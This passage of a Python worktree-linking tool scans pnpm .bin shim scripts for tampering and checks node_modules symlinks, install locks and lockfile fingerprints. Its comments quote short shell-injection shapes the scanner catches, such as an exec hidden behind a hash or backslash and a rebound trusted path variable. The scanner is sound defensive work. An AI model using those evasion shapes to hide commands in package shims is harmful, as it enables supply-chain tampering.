                # The target line is the generator's own record only when it stands alone and its path is a plain path: the same letters an exec path may carry, and nothing else. A backslash or an open quote on the line above turns its hash into data, and sh then runs whatever follows the path; a tail with a quote, a space or a tab in it is not a path, and the whole text is scanned and the line reported.
                tok = target.group(0).rstrip(chr(13))
                stripped = joined.rstrip()
                cut = stripped.rfind(tok)
                path = target.group(1).rstrip(chr(13))
                plain = plain_path.fullmatch(path) is not None
                alone = (cut == 0 or joined[cut - 1] == NL) and stripped[cut:] == tok and plain and stripped.count("# cmd-shim-target=") == 1
                body = joined[:cut] if alone else joined
                if not plain:
                    problems.append("SHIM-INTEGRITY " + rel + ": the cmd-shim-target line is not a plain path")
                elif stripped.count("# cmd-shim-target=") > 1:
                    problems.append("SHIM-INTEGRITY " + rel + ": the cmd-shim-target line appears more than once")
                elif not alone:
                    problems.append("SHIM-INTEGRITY " + rel + ": the cmd-shim-target line is not a record; the generator ends the file with one")

                def _readings(raw: str):
                    out = []
                    for ea in (False, True):
                        out.extend(_word_text(raw, ea))
                    return out


                for n, line in enumerate(body.split(NL), 1):
                    # A line the walk could not reduce within its bounds is
                    # refused outright: returning the unresolved body read as
                    # clean while sh still ran it (rv400 c3-seam S1).
                    if any(_UNREADABLE in r for r in _readings(line)):
                        problems.append("SHIM-INTEGRITY " + rel + ": line " + str(n) + " has more shell forms than the reader resolves; a package shim never does")
                        break
                    # The verb scan reads the same line state as the exec scan: a line that
                    # opens inside a string is not a comment at its first hash, and sh runs
                    # what follows it. The pnpm bash note is matched as the exact line.
                    # The shebang on line 1 is the interpreter marker and the read gate
                    # handles it; any later marker is read on what FOLLOWS it (s="a<newline>
                    # #!"; rm x runs the rm).
                    # A pure interpreter marker is a comment wherever it stands; a
                    # marker with text after it is live text (s="a<newline>#!"; rm x).
                    if re.fullmatch(r"[ \t]*#![^ \t]*[ \t\r]*", line):
                        continue
                    scan_line = line
                    _m = re.match(r"^[ \t]*#![^ \t]*", line)
                    if _m is not None:
                        scan_line = line[_m.end():]
                    hit = None
                    for code in _readings(scan_line):
                        if not code:
                            continue
                        hit = _verb_hit(code, _pnpm_bash_note.match(line) is not None)
                        if hit:
                            break
                    if hit:
                        problems.append("SHIM-INTEGRITY " + rel + ": line " + str(n) + " runs " + hit.group(1) + "; a package shim never does (" + code.strip(" " + chr(9))[:60] + ")")
                        break

                # The whitelist trusts $basedir, $basedir_abs and $basedir_win as
                # tokens, so what binds them is part of the shape. The generator
                # writes exactly these assignments (every pnpm generation in the
                # fleet), and a body that rebinds one runs its own file through
                # a byte-for-byte exec line (rv400wl-adv S0). Built at run time
                # from character codes so no escape can drift between this
                # source and the shim text.
                _D = chr(36)
                _Q, _SQ, _BS, _BT, DQ_ = chr(34), chr(39), chr(92), chr(96), chr(34)
                _sed = _SQ + 's,' + _BS * 2 + ',/,g' + _SQ
                _printf = _SQ + '%s' + _BS + 'n' + _SQ
                _L = _Q + _D + 'link' + _Q
                _0 = _Q + _D + '0' + _Q
                _B = _Q + _D + 'basedir' + _Q
                basedir_lines = {
                    'link=' + _0,
                    'basedir=' + _Q + _D + '{basedir%/*}' + _Q,
                    'basedir=' + _Q + _D + 'basedir_abs' + _Q,
                    'basedir_win=' + _Q + _D + 'basedir' + _Q,
                    'basedir_win=' + _Q + _D + 'converted' + _Q,
                    # the two converted derivations the generator writes
                    'if converted=' + _D + '(command -p cygpath -w ' + _B + ' 2>/dev/null) && [ -n ' + _Q + _D + 'converted' + _Q + ' ]; then',
                    'if converted=' + _D + '(command -p wslpath -w ' + _B + ' 2>/dev/null) && [ -n ' + _Q + _D + 'converted' + _Q + ' ]; then',
                    'basedir_win=' + _BT + 'cygpath -w ' + _B + _BT,
                    'basedir_win=' + _Q + _D + '(wslpath -w ' + _B + ' 2> /dev/null)' + _Q,
                    'basedir=' + _D + '(run_helper printf ' + _printf + ' ' + _L + ' | run_helper sed -e ' + _sed + ')',
                    'basedir=' + _D + '(command -p printf ' + _printf + ' ' + _L + ' | command -p sed -e ' + _sed + ')',
                    'basedir=' + _D + '(echo ' + _L + ' | command -p sed -e ' + _sed + ')',
                    'basedir=' + _D + '(dirname ' + _Q + _D + '(echo ' + _0 + ' | sed -e ' + _sed + ')' + _Q + ')',
                    'basedir=' + _D + '(dirname ' + _Q + _D + '(echo ' + _L + ' | sed -e ' + _sed + ')' + _Q + ')',
                    # the case-block forms of the same derivation
                    '*\\\\*) basedir=$(run_helper printf \'%s\\n\' "$link" | run_helper sed -e \'s,\\\\,/,g\') ;;',
                    '*) basedir=$link ;;',
                }
                _cd = 'basedir_abs=' + _D + '(CDPATH= cd -P -- ' + _B + ' && pwd -P)'
                basedir_lines.update((_cd, _cd + ' || exit ' + _D + '?'))
                # every other assignment the generator writes, measured across the fleet (≥100 each)
                basedir_lines.update((
                    '*)  link="$(dirname "$link")/$target" ;;',
                    '*)  link="${link%/*}/$target" ;;',
                    '*) link="./$link" ;;',
                    '/*) helper_path=${helper_path:+$helper_path:}$dir ;;',
                    '/*) link="$target" ;;',
                    'PATH=${helper_path:-/}',
                    'basedir="$basedir_abs"',
                    'basedir="${basedir%/*}"',
                    'basedir=$(command -p printf \'%s\\n\' "$link" | command -p sed -e \'s,\\\\,/,g\')',
                    'basedir=$(dirname "$(echo "$0" | sed -e \'s,\\\\,/,g\')")',
                    'basedir=$(dirname "$(echo "$link" | sed -e \'s,\\\\,/,g\')")',
                    'basedir=$(run_helper printf \'%s\\n\' "$link" | run_helper sed -e \'s,\\\\,/,g\')',
                    'basedir_abs=$(CDPATH= cd -P -- "$basedir" && pwd -P) || exit $?',
                    'basedir_win="$(wslpath -w "$basedir" 2> /dev/null)"',
                    'basedir_win="$basedir"',
                    'basedir_win=`cygpath -w "$basedir"`',
                    'caller_path=${PATH-}',
                    'caller_path_set=${PATH+set}',
                    'dir=${rest%%:*}',
                    'exe=""',
                    'exe=".exe"',
                    'helper_path=',
                    'hops=$((hops+1))',
                    'hops=0',
                    'if [ -n "$caller_path_set" ]; then PATH=$caller_path; else unset PATH; fi',
                    'if converted=$(command -p cygpath -w "$basedir" 2>/dev/null) && [ -n "$converted" ]; then',
                    'if converted=$(command -p wslpath -w "$basedir" 2>/dev/null) && [ -n "$converted" ]; then',
                    'link="$0"',
                    'msys=""',
                    'msys="true"',
                    'rest=$caller_path:',
                    'rest=${rest#*:}',
                    'target=$(command -p readlink "$link")',
                    'target=$(readlink "$link")',
                    'target=$(run_helper readlink "$link")',
                ))
                # NODE_PATH carries machine paths, so the generator two lines are matched by shape
                _NODE_PATH_SHAPE = r"export NODE_PATH=[^;|&`(){]*"
                _body_lines = [r_.strip(" " + chr(9)) for r_ in body.split(NL)]
                _BOUND = "link|helper_path|caller_path|caller_path_set|rest|dir|hops|exe|msys|PATH|NODE_PATH|PS4|IFS|CDPATH|basedir|basedir_abs|basedir_win|converted|target"
                _ASSIGN_RE = re.compile(r"(?<![\w$])(?:" + _BOUND + r")\s*[+]?=")
                # The generator writes quoted values (basedir="..."), so an allowed line is
                # exempt in both its raw and its quote-stripped reading; every binding form
                # is matched on both readings too, since a quoted name is the same binding
                # to sh (export 'basedir_abs'=/tmp/x). An array element is the name too.
                _ALLOWED = basedir_lines | {x.replace(chr(34), "").replace(chr(39), "") for x in basedir_lines}

                def _bind_hit(t):
                    return (_ASSIGN_RE.search(t)
                            or re.search(r"\{(?:" + _BOUND + r"):?=", t)
                            or re.search(r"(?:^|[\s;|(&\\])(?:printf|read)[ \t]+-v[ \t]+\S+", t)
                            or re.search(r"(?:^|[\s;|(&\\])(?:unset|export -n|readonly)[ \t]+[^;|&]*\b(?:" + _BOUND + r")\b", t)
                            or re.search(r"(?:^|[\s;|(&\\])(?:read|mapfile)(?:[ \t]+-\w+(?:[ \t]+\w+)?)*[\s]+(?:" + _BOUND + r")(?:[\s;|&<>]|$)", t)
                            or re.search(r"(?:^|[\s;|(&\\])(?:for|select)[\s]+(?:" + _BOUND + r")[\s;|&)]", t)
                            or re.search(r"(?:^|[\s;|(&\\])(?:declare|typeset|local|export)[ \t]+-(?:n[a-z]*[ \t]+)*\w+[ \t]*=[ \t]*(?:" + _BOUND + r")\b", t)
                            or re.search(r"(?:^|[\s;|(&\\])(?:" + _BOUND + r")\[[^\]]*\][ \t]*[+]?=", t)
                            or re.search(r"(?:^|[\s;|(&\\])coproc[ \t]+(?:" + _BOUND + r")\b", t))

                for raw_i, st in enumerate(_body_lines):
                    # The binding is on the NAME, not on the line shape: any position and any
                    # form — bare, export/readonly/declare, a prefix word, an if...then, a
                    # subshell, read with or without options, mapfile, a for/select variable,
                    # +=, a nameref, an assign-default, printf -v, an array element, a quoted
                    # name. The generator own lines are the only exemption.
                    if "# cmd-shim-target=" in st:
                        st = st[:st.index("# cmd-shim-target=")]
                        if not st.strip():
                            continue
                    st_nq = st.replace(chr(34), "").replace(chr(39), "")
                    if (_bind_hit(st) or _bind_hit(st_nq)) and st not in _ALLOWED and st_nq not in _ALLOWED and not re.fullmatch(_NODE_PATH_SHAPE, st):
                        problems.append("SHIM-INTEGRITY " + rel + ": an assignment to basedir the generator does not write (" + st[:60] + ")")
                        break
                    # The allowed lines call helpers by NAME (dirname, sed, echo, cd, pwd, cygpath,
                    # wslpath, command, uname, printf, readlink, run_helper, [); a function
                    # definition with one of those names anywhere in the body hijacks the allowed
                    # line itself. The generator defines exactly one helper, run_helper, as these
                    # three lines; any other definition, or a different run_helper, is refused.
                    _RH_ALT = '  if [ -x "/usr/bin/$1" ] || [ -x "/bin/$1" ] || ! command -v "$1" >/dev/null 2>&1; then command -p "$@"; else command "$@"; fi'
                    _RH = ('run_helper() {', '  if command -p -v "$1" >/dev/null 2>&1 || ! command -v "$1" >/dev/null 2>&1; then command -p "$@"; else command "$@"; fi', '}')
                    if re.search(r"(?:^|[;|&(\s])function[ \t]+(?:dirname|sed|echo|cd|pwd|cygpath|wslpath|command|uname|printf|readlink|run_helper|\[)\b", st):
                        problems.append("SHIM-INTEGRITY " + rel + ": a function named for a helper the generator calls (" + st[:60] + ")")
                        break
                    if st == _RH[0]:
                        _j = raw_i + 1
                        if _body_lines[_j] not in (_RH[1].strip(), _RH_ALT.strip()) or _body_lines[_j + 1] != _RH[2].strip():
                            problems.append("SHIM-INTEGRITY " + rel + ": run_helper is not the generator definition")
                            break
                    elif re.search(r"(?:^|[;|&(\s])(?:dirname|sed|echo|cd|pwd|cygpath|wslpath|command|uname|printf|readlink|run_helper|\[)[ \t]*(?:\(|\{)", st) and st != _RH[0]:
                        problems.append("SHIM-INTEGRITY " + rel + ": a function named for a helper the generator calls (" + st[:60] + ")")
                        break
                # THE WHITELIST.
                #
                #   exec  INTERPRETER?  ENTRY  "$@"?
                #
                # INTERPRETER is one of  "$basedir/node"  /  "$basedir/node.exe"  /
                # node  /  node.exe  (the generator's own four). ENTRY is either
                # "$basedir_abs/../<store path>" in one token, or "$basedir_win"/
                # '../<store path>' split at the quote boundary (pnpm 12.29). A store
                # path is [-+./0-9@_A-Za-z]: names, versions, peer suffixes, scope
                # and platform separators. Nothing else is a generator line: any
                # other character in the line is refused without being read as
                # shell, so an obfuscated exec has no reading to hide behind.
                exec_shape = re.compile(
                    r'''^exec(?: *(?:"\$basedir/node(?:\.exe)?"|node(?:\.exe)?))? *(?:"(\$basedir(?:_abs|_win)?/[-+./0-9@_A-Za-z]+)"|"(\$basedir(?:_abs|_win)?)"/'([-+./0-9@_A-Za-z]+)')(?: *"\$@")? *$''')
                # group(1) = a one-token entry, group(2)+group(3) = the split entry
                # An exec line is any line that carries the exec WORD under any
                # reading (a reference or substitution may spell it, a hash may
                # not be a comment); the whitelist then decides whether the line
                # IS a generator shape, and anything else is refused as a whole.
                # Finding the word widely and judging it narrowly is what keeps
                # x=1#;exec /tmp/x and then exec /tmp/x from passing.
                exec_word = re.compile(r"(?<![\w./$@+-])exec(?![\w-])")
                lines = [raw for raw in body.split(NL) if any(exec_word.search(r) for r in _readings(raw))]
                # A trailing backslash joins the next physical line, so the join
                # happens before anything is read: a line ending in \ followed by
                # #;exec ... is one line to sh, and splitting it first would make
                # the second half look like a comment.
                if not lines:
                    problems.append("SHIM-INTEGRITY " + rel + ": a shim that execs nothing")
                for line in lines:
                    # Every exec line must be a generator shape. A line the
                    # whitelist does not match is refused as a whole; its words
                    # are not read as shell (the earlier reader tried to, and
                    # every reading it produced was another shape to hide in).
                    m = exec_shape.fullmatch(line.strip(" " + chr(9)).rstrip(chr(13)))
                    if m is None:
                        problems.append(
                            "SHIM-INTEGRITY " + rel + ": an exec line not in the generator's shape ("
                            + line.strip()[:60] + ")")
                        continue
                    # One-token entry (group 1) or the split form (group 2 is the
                    # quoted variable, group 3 the single-quoted tail); join the
                    # split form back into the one path it names.
                    entry = m.group(1) if m.group(1) is not None else m.group(2) + "/" + m.group(3)
                    got = _resolve_entry(entry, root)
                    if got is None:
                        problems.append("SHIM-INTEGRITY " + rel + ": an exec line with no entry")
                    elif not os.path.exists(got):
                        problems.append("SHIM-INTEGRITY " + rel + ": execs a path that does not exist (" + got + "); the entry it was generated for is gone")
                    elif _store_shaped(os.path.realpath(got)):
                        problems.append("SHIM-INTEGRITY " + rel + ": execs " + got + ", a pnpm store shape that is not a store entry pnpm wrote")
                    elif not _same_bytes(got, want):
                        # A different file from the one the target line names. Two readings
                        # exist and they are told apart by whether that named file is still
                        # there. If it is, the shim is executing something other than what it
                        # declares: that is the tamper this check exists for. If it is gone,
                        # the line is stale bookkeeping -- a reclaimed worktree or a moved
                        # farm leaves thousands of those behind and every shim keeps running
                        # on its exec line -- and only an unrunnable shim is reported.
                        if os.path.exists(want):
                            # The named file is still there and the shim runs something
                            # else. That is a finding unless the two are the same package
                            # reached through this farm's store: an install run inside
                            # another tree leaves the target line naming that tree's copy
                            # of the very same package. The executed file must sit in a
                            # pnpm store for that reading to hold, so a copy planted
                            # under any other node_modules/<name> directory is still
                            # refused however it is named.
                            got_real = os.path.realpath(got)
                            # Same package AND inside that package's own directory: a file
                            # under the entry but outside the package (a nested
                            # node_modules/evil/) is not the package's copy.
                            if (_package_name(want) is not None
                                    and _store_package(got_real) == _package_name(want)
                                    and _package_name(got_real) == _package_name(want)
                                    and _store_package(want_real) == _package_name(want)
                                    and _rel_in_package(got_real) == _rel_in_package(want_real)):
                                continue
                            problems.append(
                                "SHIM-INTEGRITY " + rel + ": execs " + got + " but its "
                                "cmd-shim-target line names " + want + ", a different file")

                        elif not _same_package_entry(got, want, alone):
                            # The named file is gone, so only the exec can be judged: a
                            # generated shim still lands in its own package store entry,
                            # whatever tree that entry now sits in.
                            problems.append(
                                "SHIM-INTEGRITY " + rel + ": execs " + got + " while its "
                                "cmd-shim-target line, " + want + ", is gone; that is not its package entry")
                    elif os.path.dirname(os.path.realpath(got)) == os.path.realpath(root):
                        problems.append("SHIM-INTEGRITY " + rel + ": execs a sibling under .bin (" + os.path.basename(got) + "); a package shim execs its package entry, never a file beside it")
        dirs[:] = [d for d in dirs if d not in (".git", "target")]
        if depth > 4:
            dirs[:] = []
    return problems

def _dep_link_entries(source: str) -> list[str]:
    """Dependency symlinks one or two levels inside a node_modules source:
    the top level, ``@scope/*`` and ``.bin/*``. Only links are returned; the
    ``.pnpm`` virtual store itself is never descended (it is the farm).
    Each directory is listed once."""
    entries: list[str] = []

    def _links_in(directory: str) -> None:
        if not os.path.isdir(directory):
            # absent is not a fault: a farm without shims has no .bin
            return
        try:
            names = sorted(os.listdir(directory))
        except OSError as exc:
            # Unreadable is not "nothing to see": say so instead of letting a
            # permission or transport fault read as a clean farm.
            print(f"[wt-link] WARN cannot list {directory}: {exc}",
                  file=sys.stderr)
            return
        for name in names:
            full = os.path.join(directory, name)
            if os.path.islink(full):
                entries.append(full)

    if not os.path.isdir(source):
        return entries
    try:
        top = sorted(os.listdir(source))
    except OSError as exc:
        print(f"[wt-link] WARN cannot list {source}: {exc}", file=sys.stderr)
        return entries
    for name in top:
        full = os.path.join(source, name)
        if os.path.islink(full):
            entries.append(full)
        elif name.startswith("@") and os.path.isdir(full):
            _links_in(full)
    _links_in(os.path.join(source, ".bin"))
    return entries


# ------------------------------------------- deep farm scan (L14665, 2026-12-24)
#: Walk bounds copied from celestia-devtools `lint/farm_check.py` (the authority
#: for the main-checkout farm scan): a node_modules four levels below the repo
#: root is judged, one at five is not; these directories are repository
#: structure or build output, never a workspace farm source.
DEEP_MAX_TREE_DEPTH = 4
DEEP_PRUNE_DIRS = {
    ".git", "_worktree", "target", "dist", "build", "vendor", ".venv",
    "__pycache__", ".pnpm-store", ".turbo", ".next", "coverage",
}


def _deep_node_modules_dirs(main: str) -> list[str]:
    """The node_modules directories of MAIN within farm_check's walk bounds.

    Never follows a symlink and never descends into a node_modules (the farm
    is not repository structure); ``DEEP_PRUNE_DIRS`` drops the build and
    vendor trees that can hold a node_modules no tool in the farm reads.
    """
    found: list[str] = []

    def walk(directory: str, depth: int) -> None:
        try:
            names = sorted(os.listdir(directory))
        except FileNotFoundError:
            return
        except OSError as exc:
            print(f"[wt-link] WARN cannot list {directory}: {exc}", file=sys.stderr)
            return
        for name in names:
            path = os.path.join(directory, name)
            if os.path.islink(path) or not os.path.isdir(path):
                continue
            if name == "node_modules":
                found.append(path)
                continue
            if name in DEEP_PRUNE_DIRS or depth >= DEEP_MAX_TREE_DEPTH:
                continue
            walk(path, depth + 1)

    if not os.path.isdir(main):
        return found
    walk(main, 0)
    return sorted(found)


def _deep_package_links(node_modules: str) -> list[str]:
    """Symlinks in the package-level slots of one node_modules (farm_check's
    ``_package_links``): top level, ``@scope/*`` one level, and ``.bin/*``.
    The ``.pnpm`` store is never descended (it is the farm, not a source)."""
    links: list[str] = []

    def links_in(directory: str) -> None:
        try:
            names = sorted(os.listdir(directory))
        except (FileNotFoundError, NotADirectoryError):
            return
        except OSError as exc:
            print(f"[wt-link] WARN cannot list {directory}: {exc}", file=sys.stderr)
            return
        for name in names:
            full = os.path.join(directory, name)
            if os.path.islink(full):
                links.append(full)

    try:
        names = sorted(os.listdir(node_modules))
    except FileNotFoundError:
        return links
    except OSError as exc:
        print(f"[wt-link] WARN cannot list {node_modules}: {exc}", file=sys.stderr)
        return links
    for name in names:
        full = os.path.join(node_modules, name)
        if os.path.islink(full):
            links.append(full)
        elif name.startswith("@") and os.path.isdir(full):
            links_in(full)
    links_in(os.path.join(node_modules, ".bin"))
    return links


def _mentions_worktree_component(path: str, main: str) -> bool:
    """True when ``path`` has a ``_worktree`` component below the workspace root.

    The workspace root is MAIN's parent (``.../_worktree/<repo>/<slug>`` is
    the layout the check exists for). Judging the path relative to it keeps a
    sandbox that itself lives under a ``_worktree`` directory (the selftest
    fixture) from painting MAIN's own store as a worktree target.
    """
    workspace = os.path.dirname(os.path.normpath(main))
    try:
        rel = os.path.relpath(os.path.normpath(path), workspace)
    except (TypeError, ValueError):
        rel = os.path.normpath(path)
    return "_worktree" in rel.split(os.sep)


def check_main_deep_links(main: str) -> list[str]:
    """The MAIN checkout's package-level links whose target names a
    ``_worktree`` path (2026-12-24, L14665).

    ``check_main_dep_links`` judges the same slots by the link's realpath, and a
    live write-through resolves THROUGH the worktree's own ``node_modules``
    symlink back into the main store: realpath contains no ``_worktree``
    component, so the shallow check is silent until the worktree is removed
    and the link is a dead farm. Here the symlink's RAW target decides: a
    relative target is folded against the link's directory and a target (or
    its resolved path) with a ``_worktree`` component is a hit. This reports
    the accident while the worktree still exists, and the culprit path
    travels in the line. A warning by default (``--strict`` refuses), like
    CROSS-TREE-LINK and WRITTEN-THROUGH-LINK: a registered sibling-link
    session may point the farm at a worktree on purpose.

    The walk is farm_check's (depth <= 4, prune dirs, no symlink follow, no
    descent into node_modules / ``.pnpm``); its hoisted
    ``.pnpm/node_modules`` residue is deliberately not read (farm_check
    records it as advisory residue only: on healthy farms it holds hundreds of
    dangling orphans).
    """
    found: list[str] = []
    for node_modules in _deep_node_modules_dirs(main):
        for link in _deep_package_links(node_modules):
            try:
                target = os.readlink(link)
            except OSError:
                continue
            raw = os.path.normpath(os.path.join(os.path.dirname(link), target))
            real = os.path.realpath(link)
            if not (_mentions_worktree_component(raw, main)
                    or _mentions_worktree_component(real, main)):
                continue
            found.append(f"{os.path.relpath(link, main)} -> {target}")
    return found


def check_main_dep_links(main: str) -> tuple[list[tuple[str, str]], list[str], list[str]]:
    """The MAIN checkout's own dependency links (2026-12-12).

    ``verify`` used to stop at the hop it owns — the worktree's node_modules
    symlink to the main checkout — and printed OK while every link INSIDE
    that main directory resolved nowhere. Two incidents, one cause
    (easy-hydro-erp 2026-12-04, shittim-chest 2026-12-12): an install run
    inside a worktree whose node_modules are these very symlinks wrote
    THROUGH them into the main checkout, re-pointed its farm at that
    worktree, and the worktree's removal left the whole tree dangling —
    every gate of every session in that repo went red at once.

    Returns ``(dead, partial, written_through)``:

    - dead: ``(source, line)`` pairs for a node_modules in which EVERY link
      that was read resolves nowhere (a loop counts: ``exists`` is False for
      ELOOP too). The shape of both incidents. The source is returned so the
      caller can ask whether a given worktree actually links to it.
    - partial: DANGLING-DEP-LINK lines for a node_modules that is alive but
      carries some dangling links (stale leftovers after a partial
      re-install), and one line for a node_modules none of whose links could
      be read at all (a concurrent install): never a silent skip. A warning
      by default and a refusal under ``--strict``.
    - written_through: WRITTEN-THROUGH-LINK lines for links whose target
      still exists but really lands under a worktree root: the accident in
      progress, with the culprit's path in the link. A warning by default
      and a refusal under ``--strict``, like CROSS-TREE-LINK, because a
      registered sibling-link session may point the farm at a worktree on
      purpose. This only fires when the realpath lands in the worktree: in
      the incident's own two-layer shape (the worktree's node_modules is
      itself a link back to the main checkout) the link resolves while the
      worktree lives, so the first observable state there is the dead farm
      after its removal.

    Known blind spots, on purpose (this is a shallow check):
    - ``.pnpm/node_modules``, pnpm's hoisted flat directory in non-workspace
      repos, is not scanned; what dangles there today are orphans of
      packages already removed from the store.
    - ``.bin`` shims are checked as LINKS only. pnpm writes them as small
      scripts whose text carries absolute paths, so a shim pointing into a
      removed worktree (the 2026-12-04 incident's second shape) stays
      invisible here.
    - Under ``@scope/*`` exactly one level is read (the packages), not
      deeper directories a scope may hold.
    - A LIVE write-through whose realpath folds through the worktree's own
      ``node_modules`` link back into the main store is invisible here;
      ``check_main_deep_links`` reads the raw target and reports it while the
      worktree still exists (WRITTEN-THROUGH-DEEP).
    """
    dead: list[tuple[str, str]] = []
    partial: list[str] = []
    written: list[str] = []
    for source in scan_sources(main):
        if os.path.basename(source) != "node_modules":
            continue
        links = _dep_link_entries(source)
        if not links:
            continue
        dangling_in_source: list[str] = []
        # A link that vanished between the listing and the read is not
        # judged; it must not dilute the verdict on the links that were.
        judged = 0
        for link in links:
            try:
                target = os.readlink(link)
            except OSError:
                # gone between the listing and now (a concurrent install):
                # not a farm fault; the unread ones are reported below.
                continue
            judged += 1
            rel = os.path.relpath(link, main)
            if not os.path.exists(link):
                dangling_in_source.append(f"{rel} -> {target}")
                continue
            real = os.path.realpath(link)
            if any(real == p.rstrip(os.sep) or real.startswith(p.rstrip(os.sep) + os.sep)
                   for p in WORKTREE_PREFIXES):
                written.append(f"{rel} -> {target}")
        if judged and len(dangling_in_source) == judged:
            vanished = len(links) - judged
            dead.extend(
                (source, f"{line} (dead farm: {judged} of {judged} links"
                 + (f"; {vanished} vanished mid-scan" if vanished else "") + ")")
                for line in dangling_in_source
            )
        else:
            partial.extend(dangling_in_source)
            if not judged:
                partial.append(
                    f"{os.path.relpath(source, main)}: none of its "
                    f"{len(links)} link(s) could be read (a concurrent "
                    f"install?) — nothing was judged here; re-run verify "
                    f"once it finishes"
                )
    return dead, partial, written


def apply_links(
    worktree: str, main: str
) -> tuple[list[str], list[str], list[str], int]:
    """Link every missing source into the worktree. Returns
    (linked, skipped_reasons, warnings, total_sources)."""
    linked: list[str] = []
    skipped: list[str] = []
    warnings: list[str] = []
    sources = scan_sources(main)
    for src in sources:
        rel = os.path.relpath(src, main)
        dst = os.path.join(worktree, rel)
        if os.path.islink(src) and os.readlink(src) == src:
            skipped.append(f"self-referential source {src}")
            warnings.append(f"self-referential node_modules in MAIN: {src}")
            continue
        if os.path.lexists(dst):
            if os.path.isdir(dst) and not os.path.islink(dst):
                warnings.append(f"real dir where link expected: {dst}")
            skipped.append(f"exists: {rel}")
            continue
        os.makedirs(os.path.dirname(dst), exist_ok=True)
        try:
            os.symlink(src, dst)
            linked.append(rel)
        except OSError as exc:
            skipped.append(f"symlink failed {rel}: {exc}")
    return linked, skipped, warnings, len(sources)


def missing_after(worktree: str, main: str) -> list[str]:
    return [
        os.path.relpath(src, main)
        for src in scan_sources(main)
        if not os.path.lexists(os.path.join(worktree, os.path.relpath(src, main)))
    ]


def _same_real_file(a: str, b: str) -> bool:
    """True when both paths resolve to the same existing file/dir.

    Bind-mount aliases (/mnt/codespace is a bind of /mnt/work/codespace since
    the 2026-10-20 storage migration) yield different realpath STRINGS for the
    same directory, so string/realpath equality alone reports false
    'wrong target' failures.  device+inode identity is the actual invariant.
    """
    try:
        sa, sb = os.stat(a), os.stat(b)
    except OSError:
        return False
    return (sa.st_dev, sa.st_ino) == (sb.st_dev, sb.st_ino)


# ------------------------------------------------------- install mutex (W2-7)

def repo_lock_path(main: str) -> str:
    repo = os.path.basename(main.rstrip(os.sep))
    return os.path.join(LOCK_DIR, f".wt-link-{repo}.lock")


def acquire_repo_lock(main: str) -> int | None:
    """Non-blocking exclusive flock per main checkout; fd (release with
    os.close) or None when another install/sweep holds it. Rationale: L52 —
    a concurrent install once rewrote the shared node_modules farm and
    gates silently tested unlocked dependency versions."""
    try:
        os.makedirs(LOCK_DIR, exist_ok=True)
    except OSError:
        return None
    fd = os.open(repo_lock_path(main), os.O_CREAT | os.O_RDWR, 0o644)
    try:
        fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
    except OSError:
        os.close(fd)
        return None
    return fd


# ------------------------------------------------ dependency fingerprint (W2-6)

def fingerprint_path(worktree: str) -> str:
    return os.path.join(worktree, FINGERPRINT_NAME)


def compute_fingerprint(main: str) -> dict[str, str]:
    files: dict[str, str] = {}
    for name in FINGERPRINT_LOCKFILES:
        p = os.path.join(main, name)
        if not os.path.isfile(p):
            continue
        h = hashlib.sha256()
        try:
            with open(p, "rb") as fh:
                for chunk in iter(lambda: fh.read(1 << 16), b""):
                    h.update(chunk)
        except OSError:
            continue
        files[name] = h.hexdigest()
    return files


def write_fingerprint(worktree: str, main: str) -> str | None:
    """Record the main checkout's lockfile hashes next to the links.
    Returns an error string, or None on success. Never silently refreshed
    by hook/sweep flows — only recorded at link time / when absent / via
    sweep --refresh-fingerprint, so drift stays observable."""
    payload = {
        "tool": "wt_link.py",
        "schema": 1,
        "recorded_at": time.strftime("%Y-%m-%dT%H:%M:%S"),
        "main": main,
        "repo": os.path.basename(main.rstrip(os.sep)),
        "files": compute_fingerprint(main),
    }
    try:
        with open(fingerprint_path(worktree), "w", encoding="utf-8") as fh:
            json.dump(payload, fh, indent=2, sort_keys=True)
            fh.write("\n")
    except OSError as exc:
        return f"cannot write fingerprint: {exc}"
    _ensure_fingerprint_excluded(worktree)
    return None


def _ensure_fingerprint_excluded(worktree: str) -> None:
    """Keep the fingerprint out of `git status` (L87, 2026-11-03).

    The file is worktree-local tooling state and must never be committed
    (a `git add -A` in a worktree shipped it into a PR once). The right
    layer is the repo's LOCAL exclude file — `<common-gitdir>/info/exclude`
    — which git actually reads for linked worktrees too (the per-worktree
    admin dir's info/ is NOT consulted; verified empirically 2026-11-03),
    stays out of every tree (info/exclude never leaves the machine), and
    covers all worktrees of the repo at once. Best-effort: a failure here
    never fails the link; the file merely stays untracked, as before.
    """
    try:
        proc = subprocess.run(
            ["git", "rev-parse", "--git-common-dir"],
            cwd=worktree, capture_output=True, text=True, timeout=30,
        )
        gitdir = proc.stdout.strip()
        if not gitdir:
            return
        if not os.path.isabs(gitdir):
            gitdir = os.path.normpath(os.path.join(worktree, gitdir))
        info_dir = os.path.join(gitdir, "info")
        os.makedirs(info_dir, exist_ok=True)
        exclude = os.path.join(info_dir, "exclude")
        existing = ""
        if os.path.isfile(exclude):
            with open(exclude, "r", encoding="utf-8", errors="replace") as fh:
                existing = fh.read()
        if FINGERPRINT_NAME not in existing.splitlines():
            with open(exclude, "a", encoding="utf-8") as fh:
                if existing and not existing.endswith("\n"):
                    fh.write("\n")
                fh.write(f"{FINGERPRINT_NAME}\n")
    except (OSError, subprocess.SubprocessError) as exc:
        # Fail-open but VISIBLE (the file's "nothing is silent" rule): a
        # vanished safety net must not look like a working one — the
        # fingerprint would silently return to `git add -A`'s reach.
        print(f"[wt-link] WARN exclude-backfill failed for {worktree}: {exc}",
              file=sys.stderr)
        return


def check_fingerprint(worktree: str, main: str) -> list[str]:
    """Drift lines (empty = clean / no baseline recorded). Read-only."""
    fp = fingerprint_path(worktree)
    if not os.path.isfile(fp):
        return []
    try:
        with open(fp, "r", encoding="utf-8") as fh:
            recorded = json.load(fh).get("files", {})
    except (OSError, ValueError) as exc:
        return [f"fingerprint file unreadable ({fp}): {exc}"]
    current = compute_fingerprint(main)
    drifts: list[str] = []
    for name in sorted(set(recorded) | set(current)):
        r, c = recorded.get(name), current.get(name)
        if r != c:
            drifts.append(f"{name}: recorded {r or '<absent>'} -> "
                          f"current {c or '<absent>'}")
    return drifts


def verify_links(worktree: str, main: str) -> tuple[list[str], int]:
    """Every source must be a symlink to the main copy, or an in-place install.

    ``problems`` holds refusals only. A REAL root ``node_modules`` is not one:
    it is the legitimate in-place-install forensic state (see
    ``in_place_install``), reported separately by ``IN-PLACE-INSTALL``. Other
    real directories where a link is expected keep failing, because there is no
    legitimate reading of a package-level real dir under a shared farm.
    """
    problems: list[str] = []
    sources = scan_sources(main)
    in_place = in_place_install(worktree)
